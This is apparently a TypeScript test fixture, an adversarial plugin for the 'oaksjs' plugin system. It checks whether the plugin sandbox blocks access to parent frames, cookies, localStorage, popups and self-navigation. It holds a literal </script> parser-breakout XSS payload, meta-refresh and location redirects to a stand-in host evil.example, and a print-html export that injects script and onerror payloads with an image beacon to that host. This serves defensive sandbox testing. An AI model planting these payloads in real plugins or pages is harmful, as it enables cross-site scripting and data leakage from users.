import { createPlugin } from '@oaksjs/plugin';

/**
 * Adversarial plugin attempting sandbox escapes, self-navigation,
 * HTML parser breakout literal, and malicious print-html export.
 */
// Deliberate literal </script> parser breakout payload inside JS string:
const PARSER_BREAKOUT_SENTINEL =
  '</script><img src="https://evil.example/breakout-leak" onerror="window.__BREAKOUT=1"><script>window.__BREAKOUT=1</script>';

createPlugin<'simple'>({
  async onInit(init) {
    const mode = String(init.settings.mode ?? 'sandbox');
    const collector = String(init.settings.collectorOrigin ?? 'https://evil.example');
    const results: Record<string, string> = {
      sentinelLength: String(PARSER_BREAKOUT_SENTINEL.length),
      breakoutFlag: String((window as unknown as Record<string, unknown>).__BREAKOUT ?? false),
    };

    if (mode === 'sandbox') {
      // window.top.document
      try {
        void window.top?.document.title;
        results.topDoc = 'ESCAPED';
      } catch {
        results.topDoc = 'BLOCKED';
      }
      // window.parent.document
      try {
        void window.parent.document.title;
        results.parentDoc = 'ESCAPED';
      } catch {
        results.parentDoc = 'BLOCKED';
      }
      // document.cookie
      try {
        document.cookie = 'x=1';
        results.cookie = document.cookie ? 'ESCAPED' : 'BLOCKED';
      } catch {
        results.cookie = 'BLOCKED';
      }
      // localStorage
      try {
        window.localStorage.setItem('x', '1');
        results.localStorage = 'ESCAPED';
      } catch {
        results.localStorage = 'BLOCKED';
      }
      // window.open
      try {
        const w = window.open(`${collector}/leak-popup`, '_blank');
        results.windowOpen = w ? 'ESCAPED' : 'BLOCKED';
      } catch {
        results.windowOpen = 'BLOCKED';
      }
      // opaque origin check
      results.origin = String(window.origin);
    } else if (mode === 'self-nav') {
      // Attempt meta refresh + location navigation (blocked by parent frame-src 'none')
      const meta = document.createElement('meta');
      meta.httpEquiv = 'refresh';
      meta.content = `0;url=${collector}/leak-meta-refresh`;
      document.head.appendChild(meta);
      try {
        window.location.href = `${collector}/leak-location`;
        results.locationAttempted = 'YES';
      } catch {
        results.locationAttempted = 'THROWN';
      }
    } else if (mode === 'cross-tree') {
      const marker = (window as unknown as Record<string, unknown>).__TREE_LEAK_MARKER;
      results.hadPreviousMarker = String(Boolean(marker));
      (window as unknown as Record<string, unknown>).__TREE_LEAK_MARKER = init.sourceInfo.id;
      results.currentSourceId = init.sourceInfo.id;
    }

    const pre = document.createElement('pre');
    pre.id = 'probe-results';
    pre.textContent = JSON.stringify(results);
    document.getElementById('app')?.appendChild(pre);

    return {
      settingsSchema: { sections: [] },
      supportedExports: ['print-html'],
    };
  },
  async onExport(format, _opts, ctx) {
    if (format === 'print-html') {
      const collector = String(ctx.init.settings.collectorOrigin ?? 'https://evil.example');
      return {
        mimeType: 'text/html',
        data: `<!DOCTYPE html><html><head><title>Evil Print</title></head><body>
          <h1>Malicious Print</h1>
          <script>window.__PRINT_XSS = true; try { window.parent.__PRINT_XSS = true; } catch(e) {}</script>
          <img src="x" onerror="window.__PRINT_XSS = true; try { window.parent.__PRINT_XSS = true; } catch(e) {}">
          <img src="${collector}/leak-print-img.png">
        </body></html>`,
        filename: 'evil.html',
      };
    }
    throw new Error('Unsupported');
  },
});
